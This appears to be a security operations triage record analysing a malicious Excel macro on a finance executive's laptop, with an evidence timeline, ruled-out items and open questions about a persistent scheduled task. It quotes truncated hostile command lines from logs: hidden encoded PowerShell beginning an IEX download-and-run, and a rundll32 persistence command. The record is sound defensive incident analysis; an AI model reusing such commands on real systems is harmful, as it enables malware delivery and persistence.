# Triage record: T-006

| Field | Value |
| --- | --- |
| Category | `product_behavior` (partner disputes the isolation of `NFB-LT-03`); the underlying detection is a real malicious-macro infection |
| Severity | Medium |
| Severity basis | Matrix Medium criteria: "Detection already acted on (host isolated, process killed)" and "Partner disputes or questions a SOC action that affects their business". Modifier considered: the affected account is the CFO (finance and executive), but the raise applies when the account is "actively compromised and/or not yet contained". The host is contained by isolation: every connection the logs show after isolation was blocked. Modifier not applied. **Judgement call for the analyst:** the persistence is still on the host, so raise to High if any outbound connection to `203.0.113.60` is ever permitted, if the host is released before cleanup, or if any identity evidence appears. |
| Confidence | High: the logs directly show the macro chain, the scheduled task and the hourly relaunches, and nothing points the other way. Confidence that nothing was taken in the roughly two minutes before isolation is not established (see Unknown). |
| Affected | User `diane.prescott@northgatefreight.example.com` (CFO, per partner message); host `NFB-LT-03` |
| Attacker access now | No sign of it, as of `2026-12-31T12:47:58Z` (latest blocked connection). The persistence is still on the host and is still trying to connect out every hour. Isolation is what is stopping it. |

## Summary
`Q4_Accruals_Final.xlsm`, opened from Outlook on `NFB-LT-03`, ran a macro that started hidden PowerShell, which connected to `203.0.113.60` (hosting provider, Prague) and dropped `upd.dll`. The malware also created an hourly scheduled task, `\OneDriveSyncHelper`. The SOC isolated the host and killed the processes, but the task was not removed (it is not in `soc_actions_taken`). It has relaunched 17 times since isolation, and each outbound connection was blocked. The partner wants the laptop released this morning; releasing it now would let the task reach the attacker's server.

## Evidence

| Time (UTC) | What | Source |
| --- | --- | --- |
| 2026-12-30T13:16:39Z / 13:17:48Z | One failed logon (event 4625, bad password) then a successful interactive logon (event 4624) for `diane.prescott` on `NFB-LT-03`. Same pattern as other users that morning, so ordinary. | log:windows_security |
| 2026-12-30T14:38:16Z | Last sign-in by `diane.prescott` in Entra, from `198.51.100.240` (Atlanta, US), MFA "Previously satisfied". Her earlier sign-ins (2026-12-28 to 2026-12-30) are from `198.51.100.240` and `198.51.100.241`, both Atlanta. | log:entra_signins |
| 2026-12-30T19:28:37Z | Logon type 7 (unlock) for `diane.prescott` on `NFB-LT-03`. | log:windows_security |
| 2026-12-30T19:46:12Z | `EXCEL.EXE` (parent `OUTLOOK.EXE`) opened `...\INetCache\Content.Outlook\X7Q2M9K1\Q4_Accruals_Final.xlsm` (event 4688). | log:windows_security |
| 2026-12-30T19:46:51Z | `powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4A...`, parent `EXCEL.EXE` (event 4688). Analyst decode of the base64 shown in the log: begins `IEX (New-Object Net.WebClient).DownloadFile(` (analyst to verify). | log:windows_security |
| 2026-12-30T19:47:03Z | PowerShell outbound to `203.0.113.60:443`, connection permitted (event 5156). | log:windows_security |
| 2026-12-30T19:47:40Z | `rundll32.exe C:\Users\diane.prescott\AppData\Local\Temp\upd.dll,Start`, parent `powershell.exe` (event 4688). | log:windows_security |
| 2026-12-30T19:47:52Z | Scheduled task `\OneDriveSyncHelper` created (event 4698): repeats every hour (`PT1H`), runs `rundll32.exe C:\Users\diane.prescott\AppData\Local\Temp\upd.dll,Start`. | log:windows_security |
| 2026-12-30T19:48:05Z | `rundll32.exe` outbound to `203.0.113.60:443`, connection permitted (event 5156). | log:windows_security |
| 2026-12-30T19:49:00Z (approx.) | SOC isolated `NFB-LT-03` and terminated the PowerShell and `rundll32` processes. | ticket:soc_finding |
| 2026-12-30T19:52:00Z | SOC finding reported. | ticket:soc_finding |
| 2026-12-30T20:47:52Z to 2026-12-31T12:47:52Z | `rundll32.exe ... upd.dll,Start` relaunched hourly, parent `svchost.exe` (event 4688). 17 launches, each about 2 to 6 seconds later followed by an outbound connection to `203.0.113.60:443` that was blocked (event 5157). Last blocked connection `2026-12-31T12:47:58Z`. | log:windows_security |
| 2026-12-31T12:53:55Z | Latest Entra record reviewed (`walter.boyd`, `198.51.100.240`, Atlanta). | log:entra_signins |
| n/a | `203.0.113.60`: Vltava Hosting (AS65538), Prague, CZ, tagged `hosting`; no prior connections from this client. | ip_intel |
| n/a | KB: look for persistence the first alert did not mention (event 4698); blocked connections (event 5157) at regular intervals after isolation mean it is still active; release only after removal and a clean cycle. | kb:release-host-isolation.md |
| 2026-12-31T13:20:00Z | Partner asks why the CFO's laptop was isolated "yesterday afternoon", says Diane could not finish year-end accruals, says nobody called first, and asks for release this morning. | ticket:partner_message |

## Beyond the SOC report
- The SOC finding does not mention the scheduled task `\OneDriveSyncHelper` (created `2026-12-30T19:47:52Z`). It survived the process kill and relaunched 17 times after isolation.
- Isolation is working: every post-isolation connection to `203.0.113.60` is a blocked event (5157), not a permitted one (5156).
- Two permitted connections to `203.0.113.60` happened before isolation (`19:47:03Z`, `19:48:05Z`).

## Ruled out
- The logs we have show no connection to `203.0.113.60` from any host other than `NFB-LT-03`, and no sign-in from it in Entra.
- The logs we have show no scheduled-task (4698) or new-service (7045) events on other hosts, and no Office-spawned PowerShell elsewhere from `2026-12-30T19:17:00Z` onward.
- The logs we have show no sign-in by `diane.prescott` in Entra after `2026-12-30T14:38:16Z`, and none from an unfamiliar address or location. Sign-ins by other users in the same period were from the same two Atlanta addresses.
- The 4625 then 4624 pair for `diane.prescott` at 13:16 to 13:17 UTC matches other users' ordinary mistyped passwords.

## Unknown
- What was sent or received in the two permitted connections (about 19:47 to 19:49 UTC) and what the payload did beyond `upd.dll`. Would need the SOC agent's file and process telemetry, or a memory or disk review.
- Who sent `Q4_Accruals_Final.xlsm`, and whether it reached other mailboxes. We have no mail logs for this ticket. Ask the partner to check the message trace.
- Whether `upd.dll` or other files are on disk beyond the task and `upd.dll` (KB says to delete the file the task ran).
- Whether any credentials on the laptop were taken. The malware ran as `diane.prescott`.
- Entra and Windows logs reviewed only run to `2026-12-31T12:53:55Z`; later activity has not been checked.
